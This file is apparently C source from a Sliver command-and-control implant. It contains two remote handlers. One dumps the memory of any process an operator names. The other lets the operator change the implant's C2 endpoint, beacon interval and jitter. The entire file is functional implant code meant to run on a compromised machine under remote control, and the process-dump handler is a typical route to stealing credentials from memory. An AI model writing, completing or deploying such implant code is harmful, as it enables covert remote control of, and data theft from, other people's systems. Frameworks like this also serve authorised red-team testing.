/* src/rpc/misc_rpc.c - procdump and reconfigure (v0.28 W1 step 6).
 *
 * Both used to live inside a `#if defined(_WIN32)` that no longer protected anything: the platform
 * layer provides sliver_process_dump on both sides (the POSIX one reports "unsupported"), and the
 * reconfigure path only touches the runtime.
 */
#include "handlers/handlers.h"

#include "sliver/log.h"
#include "sliver/proc.h"
#include "sliver/runtime.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int handle_procdump(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t pid = 0;
  int32_t timeout = 0;
  unsigned char *dump = NULL;
  size_t dump_len = 0;
  int rc;
  if (sliver_procdump_req_decode(req->data, req->data_len, &pid, &timeout) != 0) {
    return sliver_process_dump_encode(out, NULL, 0, "procdump: missing pid");
  }
  (void)timeout; /* MiniDumpWriteDump has no caller-supplied budget */
  rc = sliver_process_dump(pid, &dump, &dump_len);
  if (rc != 0) {
    return sliver_process_dump_encode(out, NULL, 0, "procdump: cannot dump the process");
  }
  rc = sliver_process_dump_encode(out, dump, dump_len, NULL);
  free(dump);
  return rc;
}

int handle_reconfigure(const sliver_envelope_t *req, sliver_buf_t *out) {
  int64_t reconnect_ns = 0;
  int64_t beacon_interval_ns = 0;
  int64_t beacon_jitter_ns = 0;
  char c2_uri[1024];
  const char *err = NULL;
  if (sliver_reconfigure_req_decode(req->data, req->data_len, &reconnect_ns, &beacon_interval_ns,
                                    &beacon_jitter_ns, c2_uri, sizeof(c2_uri)) != 0) {
    return sliver_empty_response_encode(out, "reconfigure: malformed request");
  }
  if (reconnect_ns != 0 && sliver_runtime_set_reconnect_interval_ns(reconnect_ns) != 0) {
    err = "reconfigure: reconnect interval out of range";
  }
  if (err == NULL && beacon_interval_ns != 0 &&
      sliver_runtime_set_beacon_interval_ns(beacon_interval_ns) != 0) {
    err = "reconfigure: beacon interval out of range";
  }
  if (err == NULL && beacon_jitter_ns != 0 &&
      sliver_runtime_set_beacon_jitter_ns(beacon_jitter_ns) != 0) {
    err = "reconfigure: beacon jitter out of range";
  }
  if (err == NULL && c2_uri[0] != '\0' && sliver_runtime_set_c2_url(c2_uri) != 0) {
    err = "reconfigure: bad C2 endpoint";
  }
  return sliver_empty_response_encode(out, err);
}
